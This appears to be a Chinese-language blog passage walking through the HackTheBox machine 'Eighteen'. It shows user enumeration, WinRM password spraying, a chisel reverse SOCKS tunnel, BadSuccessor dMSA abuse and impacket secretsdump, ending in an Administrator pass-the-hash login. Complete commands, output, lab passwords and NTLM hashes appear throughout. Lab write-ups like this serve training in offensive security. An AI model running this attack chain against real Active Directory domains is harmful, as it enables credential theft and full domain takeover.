┌─[us-dedivip-3]─[10.10.15.22]─[zeeker001fr@htb-gbtutjnwsz-htb-cloud-com]─[~]
└──╼ [★]$ grep 'EIGHTEEN' rid_user | awk -F '\' '{print $2}'
Enterprise Read-only Domain Controllers
Administrator
Guest
krbtgt
Domain Admins
Domain Users
Domain Guests
Domain Computers
Domain Controllers
Cert Publishers
Schema Admins
Enterprise Admins
Group Policy Creator Owners
Read-only Domain Controllers
Cloneable Domain Controllers
Protected Users
Key Admins
Enterprise Key Admins
Forest Trust Accounts
External Trust Accounts
RAS and IAS Servers
Allowed RODC Password Replication Group
Denied RODC Password Replication Group
DC01$
DnsAdmins
DnsUpdateProxy
mssqlsvc
SQLServer2005SQLBrowserUser$DC01
HR
IT
Finance
jamie.dunn
jane.smith
alice.jones
adam.scott
bob.brown
carol.white
dave.green
```

拿去检测winrm:

```bash
┌─[us-dedivip-3]─[10.10.15.22]─[zeeker001fr@htb-gbtutjnwsz-htb-cloud-com]─[~]
└──╼ [★]$ nxc winrm eighteen.htb  -u users.txt -p 'iloveyou1'
```

![image-20260903210812108](./images/06.webp)

​ adam.scott:iloveyou1

[Hackplayers/evil-winrm: The ultimate WinRM shell for hacking/pentesting](https://github.com/Hackplayers/evil-winrm)

这里用evil-winrm

```bash
evil-winrm -i eighteen.htb -u 'adam.scott' -p 'iloveyou1'
```

![image-20260903211552543](./images/07.webp)

```bash
*Evil-WinRM* PS C:\Users\adam.scott\Documents> ls ../desktop

    Directory: C:\Users\adam.scott\desktop

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-ar---          9/3/2026  12:03 PM             34 user.txt

*Evil-WinRM* PS C:\Users\adam.scott\Documents> gc ../desktop/user.txt
3b787e148013e6ae37e4be945b82a3a5
```

查看权限：

```bash
whoami /all
*Evil-WinRM* PS C:\Users\adam.scott\Documents> whoami /all

USER INFORMATION
----------------

User Name           SID
=================== =============================================
eighteen\adam.scott S-1-5-21-1152179935-589108180-1989892463-1609

GROUP INFORMATION
-----------------

Group Name                                 Type             SID                                           Attributes
========================================== ================ ============================================= ==================================================
Everyone                                   Well-known group S-1-1-0                                       Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                              Alias            S-1-5-32-545                                  Mandatory group, Enabled by default, Enabled group
BUILTIN\Pre-Windows 2000 Compatible Access Alias            S-1-5-32-554                                  Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Management Users            Alias            S-1-5-32-580                                  Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                       Well-known group S-1-5-2                                       Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users           Well-known group S-1-5-11                                      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization             Well-known group S-1-5-15                                      Mandatory group, Enabled by default, Enabled group
EIGHTEEN\IT                                Group            S-1-5-21-1152179935-589108180-1989892463-1604 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication           Well-known group S-1-5-64-10                                   Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Mandatory Level     Label            S-1-16-8192

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeMachineAccountPrivilege     Add workstations to domain     Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled

USER CLAIMS INFORMATION
-----------------------

User claims unknown.

Kerberos support for Dynamic Access Control on this device has been disabled.
```

Mandatory Label\Medium Mandatory Level Label S-1-16-8192 斌没有可以直接利用的特权

看系统信息：

```bash
systeminfo
systeminfo.exe : ERROR: Access denied
    + CategoryInfo          : NotSpecified: (ERROR: Access denied:String) [], RemoteException
    + FullyQualifiedErrorId : NativeCommandError
```

利用poershell语法：

```bash
get-computerinfo
```

不知为何，evil-winrm卡住。

查看能否定位到域控：

```bash
 nltest /dsgetdc:eighteen.htb
```

```bash
*Evil-WinRM* PS C:\Users\adam.scott\Documents> nltest /dsgetdc:eighteen.htb
           DC: \\DC01.eighteen.htb
      Address: \\dead:beef::1a80:8e36:7aa7:90a3
     Dom Guid: ffbf214a-6cd4-464a-940d-22fdbae2d036
     Dom Name: eighteen.htb
  Forest Name: eighteen.htb
 Dc Site Name: Default-First-Site-Name
Our Site Name: Default-First-Site-Name
        Flags: PDC GC DS LDAP KDC TIMESERV GTIMESERV WRITABLE DNS_DC DNS_DOMAIN DNS_FOREST CLOSE_SITE FULL_SECRET WS DS_8 DS_9 DS_10 KEYLIST DS_13
The command completed successfully
```

从Flags来看，这是一台完整的域控。

寻找公开利用：

[BadSuccessor：在 Active Directory 环境中滥用 dMSA 发动提权攻击](https://www.akamai.com/zh/blog/security-research/abusing-dmsa-for-privilege-escalation-in-active-directory)

查看内部开放的端口：

```bash
netstat -ano
UDP    [dead:beef::1a80:8e36:7aa7:90a3]:53  *:*                                    2696
  UDP    [fe80::9674:23fb:d44:4cae%3]:53  *:*                                    2696
  UDP    [fe80::9674:23fb:d44:4cae%3]:88  *:*                                    820
  UDP    [fe80::9674:23fb:d44:4cae%3]:464  *:*                                    820

Active Connections

  Proto  Local Address          Foreign Address        State           PID
  TCP    10.129.64.101:5985     10.10.15.22:55430      ESTABLISHED     4
  TCP    10.129.64.101:64032    DC01:domain            TIME_WAIT       0
  TCP    [::1]:389              DC01:49680             ESTABLISHED     820
  TCP    [::1]:389              DC01:49682             ESTABLISHED     820
  TCP    [::1]:389              DC01:51054             ESTABLISHED     820
  TCP    [::1]:389              DC01:51056             ESTABLISHED     820
  TCP    [::1]:389              DC01:53251             ESTABLISHED     820
  TCP    [::1]:49680            DC01:ldap              ESTABLISHED     2704
  TCP    [::1]:49682            DC01:ldap              ESTABLISHED     2704
  TCP    [::1]:51054            DC01:ldap              ESTABLISHED     2620
  TCP    [::1]:51056            DC01:ldap              ESTABLISHED     2620
  TCP    [::1]:53251            DC01:ldap              ESTABLISHED     2696
  TCP    [fe80::9674:23fb:d44:4cae%3]:135  DC01:64034             ESTABLISHED     384
  TCP    [fe80::9674:23fb:d44:4cae%3]:389  DC01:52915             ESTABLISHED     820
  TCP    [fe80::9674:23fb:d44:4cae%3]:389  DC01:52916             ESTABLISHED     820
  TCP    [fe80::9674:23fb:d44:4cae%3]:389  DC01:52920             ESTABLISHED     820
  TCP    [fe80::9674:23fb:d44:4cae%3]:445  DC01:64037             ESTABLISHED     4
  TCP    [fe80::9674:23fb:d44:4cae%3]:49678  DC01:51458             ESTABLISHED     820
  TCP    [fe80::9674:23fb:d44:4cae%3]:49678  DC01:51497             ESTABLISHED     820
  TCP    [fe80::9674:23fb:d44:4cae%3]:49678  DC01:64036             ESTABLISHED     820
  TCP    [fe80::9674:23fb:d44:4cae%3]:51458  DC01:49678             ESTABLISHED     2648
  TCP    [fe80::9674:23fb:d44:4cae%3]:51497  DC01:49678             ESTABLISHED     820
  TCP    [fe80::9674:23fb:d44:4cae%3]:52915  DC01:ldap              ESTABLISHED     2696
  TCP    [fe80::9674:23fb:d44:4cae%3]:52916  DC01:ldap              ESTABLISHED     2648
  TCP    [fe80::9674:23fb:d44:4cae%3]:52920  DC01:ldap              ESTABLISHED     2648
  TCP    [fe80::9674:23fb:d44:4cae%3]:64034  DC01:epmap             ESTABLISHED     820
  TCP    [fe80::9674:23fb:d44:4cae%3]:64036  DC01:49678             ESTABLISHED     820
  TCP    [fe80::9674:23fb:d44:4cae%3]:64037  DC01:microsoft-ds      ESTABLISHED     4
```

作为ad控制器，开放这些端口很正常，但是在kali当中访问不到这些端口，使用chisel来进行socket代理：

```bahs
https://github.com/jpillora/chisel/releases/download/v1.12.0/chisel_1.12.0_windows_amd64.zip
```

在kali下载完，上传之前创建文件夹：

```bash
sl (ni -type d $env:programdata\tooling)
```

![image-20260904091458777](./images/08.webp)

kali开启server端监听：

```bash
chisel server -p 9595 --reverse
```

用户端：

```bash
./chisel client 10.10.15.22:9595 R:1080:socks
```

![image-20260904091921596](./images/09.webp)

建立proxy_chian文件：

```bash
┌─[us-dedivip-3]─[10.10.15.22]─[zeeker001fr@htb-u5stpf4p97-htb-cloud-com]─[~]
└──╼ [★]$ cat proxy_chain.conf
strict_chain
proxy_dns
tcp_read_time_out 15000
tcp_connect_time_out 8000

[ProxyList]
socks5 127.0.0.1 1080
```

严格链，代理dns,tcp读取超时，tcp链接超时。

上传BadSuccessor.exe:

```bash
https://github.com/ibaiC/BadSuccessor/tree/main
```

![image-20260905152250325](./images/10.webp)

请确定您拥有写入权限的目标 OU：

```bash
./BadSuccessor.exe find
[*] OUs you have write access to:
    -> OU=Domain Controllers,DC=eighteen,DC=htb
       Privileges: GenericWrite, GenericAll
    -> OU=Staff,DC=eighteen,DC=htb
       Privileges: GenericWrite, GenericAll, CreateChild
```

![image-20260905152301394](./images/11.webp)

创建一个恶意的 dMSA，以窃取目标账户的权限:

查看Dcip:

```bash
           DC: \\DC01.eighteen.htb
      Address: \\10.129.65.69
     Dom Guid: ffbf214a-6cd4-464a-940d-22fdbae2d036
     Dom Name: eighteen.htb
  Forest Name: eighteen.htb
 Dc Site Name: Default-First-Site-Name
Our Site Name: Default-First-Site-Name
        Flags: PDC GC DS LDAP KDC TIMESERV GTIMESERV WRITABLE DNS_DC DNS_DOMAIN DNS_FOREST CLOSE_SITE FULL_SECRET WS DS_8 DS_9 DS_10 KEYLIST DS_13
The command completed successfully
```

address后面就是dcip

```bash
./BadSuccessor.exe escalate -targetOU "OU=Staff,DC=eighteen,DC=htb" -dmsa enc_dmsa -targetUser "CN=Administrator,CN=Users,DC=eighteen,DC=htb" -dnshostname enc_dmsa -user adam.scott -dc-ip 10.129.65.69

Researcher: @YuG0rd
Author: @kreepsec

[*] Creating dMSA object...
[*] Inheriting target user privileges
    -> msDS-ManagedAccountPrecededByLink = CN=Administrator,CN=Users,DC=eighteen,DC=htb
    -> msDS-DelegatedMSAState = 2
[+] Privileges Obtained.
[*] Setting PrincipalsAllowedToRetrieveManagedPassword
    -> msDS-GroupMSAMembership = adam.scott
[+] Setting userAccountControl attribute
[+] Setting msDS-SupportedEncryptionTypes attribute

[+] Created dMSA 'enc_dmsa' in 'OU=Staff,DC=eighteen,DC=htb', linked to 'CN=Administrator,CN=Users,DC=eighteen,DC=htb' (DC: 10.129.65.69)

[*] Phase 4: Use Rubeus or Kerbeus BOF to retrieve TGS and Password Hash
    -> Step 1: Find luid of krbtgt ticket
     Rubeus:      .\Rubeus.exe triage
     Kerbeus BOF: krb_triage BOF

    -> Step 2: Get TGT of Windows 2025/24H2 system with a delegated MSA setup and migration finished.
     Rubeus:      .\Rubeus.exe dump /luid:<luid> /service:krbtgt /nowrap
     Kerbeus BOF: krb_dump /luid:<luid>

    -> Step 3: Use ticket to get a TGS ( Requires Rubeus PR: https://github.com/GhostPack/Rubeus/pull/194 )
    Rubeus:      .\Rubeus.exe asktgs /ticket:TICKET_FROM_ABOVE /targetuser:enc_dmsa$ /service:krbtgt/domain.local /dmsa /dc:<DC hostname> /opsec /nowrap
```

![image-20260905201248543](./images/12.webp)

一旦恶意 dMSA 被创建出来，就可以利用标准的 Kerberos 攻击手段来获取凭证信息：

票据编号/票据序列号:

使用 `getST.py` 获取 dMSA 的 TGS 票据:

[impacket/examples/getST.py at master · fortra/impacket](https://github.com/fortra/impacket/blob/master/examples/getST.py)

```bash
proxychains4 impacket-getST  -impersonate 'enc_dmsa$' -dmsa eighteen.htb/adam.scott -self
┌──(kali㉿kali)-[~/Desktop]
└─$ proxychains4 impacket-getST  -impersonate 'enc_dmsa$' -dmsa eighteen.htb/adam.scott -self
[proxychains] config file found: /etc/proxychains.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] DLL init: proxychains-ng 4.17
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

Password:
[-] CCache file is not found. Skipping...
[*] Getting TGT for user
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  EIGHTEEN.HTB:88  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  EIGHTEEN.HTB:88  ...  OK
Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
```

需要同步时间：

关闭时间自动同步：

```bash
sudo timedatectl set-ntp false
```

同步时间：

```bash
sudo date -s "$(curl -sI http://10.129.65.69 | grep '^Date:' | cut -d' ' -f2-)"
```

获取凭据：

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ proxychains4 impacket-getST  -impersonate 'enc_dmsa$' -dmsa eighteen.htb/adam.scott -self
[proxychains] config file found: /etc/proxychains.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] DLL init: proxychains-ng 4.17
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

Password:
[-] CCache file is not found. Skipping...
[*] Getting TGT for user
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  EIGHTEEN.HTB:88  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  EIGHTEEN.HTB:88  ...  OK
[*] Impersonating enc_dmsa$
[*] Requesting S4U2self
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  10.129.65.69:88  ...  OK
[*] Current keys:
[*] EncryptionTypes.aes256_cts_hmac_sha1_96:d7e94c56217c35e24d3a78a0ddd263765388268af00f747a29e6399d30aeaf4a
[*] EncryptionTypes.aes128_cts_hmac_sha1_96:39b61af56339809ff7b53db7d5607ffd
[*] EncryptionTypes.rc4_hmac:da8d1e69814c4bc2997f4687f7baff1a
[*] Previous keys:
[*] EncryptionTypes.rc4_hmac:0b133be956bfaddf9cea56701affddec
[*] Saving ticket in enc_dmsa$@[email protected]
```

![image-20260905201342262](./images/13.webp)

凭据：

```bash
enc_dmsa$@[email protected]
```

```bash
export KRB5CCNAME='enc_dmsa$@[email protected]'
```

Administrator哈希提取：

```bash
─(kali㉿kali)-[~/Desktop]
└─$ proxychains4  impacket-secretsdump -k dc01.eighteen.htb -just-dc-user Administrator
```

![image-20260905201827447](./images/14.webp)

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ proxychains4  impacket-secretsdump -k dc01.eighteen.htb -just-dc-user Administrator
[proxychains] config file found: /etc/proxychains.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] DLL init: proxychains-ng 4.17
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[proxychains] Strict chain  ...  127.0.0.1:1080  ...  dc01.eighteen.htb:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  EIGHTEEN.HTB:88  ...  OK
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  dc01.eighteen.htb:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...M  dc01.eighteen.htb:49678  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  EIGHTEEN.HTB:88  ...  OK
Administrator:500:aad3b435b51404eeaad3b435b51404ee:0b133be956bfaddf9cea56701affddec:::
[*] Kerberos keys grabbed
Administrator:0x14:977d41fb9cb35c5a28280a6458db3348ed1a14d09248918d182a9d3866809d7b
Administrator:0x13:5ebe190ad8b5efaaae5928226046dfc0
Administrator:aes256-cts-hmac-sha1-96:1acd569d364cbf11302bfe05a42c4fa5a7794bab212d0cda92afb586193eaeb2
Administrator:aes128-cts-hmac-sha1-96:7b6b4158f2b9356c021c2b35d000d55f
Administrator:0x17:0b133be956bfaddf9cea56701affddec
[*] Cleaning up...
```

Administrator的NTLMhash:

```bash
Administrator:500:aad3b435b51404eeaad3b435b51404ee:0b133be956bfaddf9cea56701affddec:::
```

登录Administrator:

```bash
evil-winrm -i 10.129.65.69 -u Administrator -H 0b133be956bfaddf9cea56701affddec
```

![image-20260905202358029](./images/15.webp)

## 总结

前前后后终于打完了，主要问题出现在代理那一块，首先得正确修改proxychain的配置文件，可能是hackthebox上的pwnbox对端口进行限制了，最后kali才打下来。新知识点很多，windowsshell的连接，通过 SMB的RID枚举用户。MSSQL的使用，伪装登录，密码喷洒。设置代理，应用走代理，kers的初次相遇。CVE的快速入手，nxc工具的使用，impacket工具套件的使用。AD域，DCIP等在windows上的新概念。

、

[HTB Eighteen](https://grrchmy.cn/2026/09/05/htb-eighteen/)
<https://grrchmy.cn/2026/09/05/htb-eighteen/>

作者
:   清屿

发布于
:   2026年9月5日

更新于
:   2026年9月5日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际

[#HTB](https://grrchmy.cn/tag/htb/)
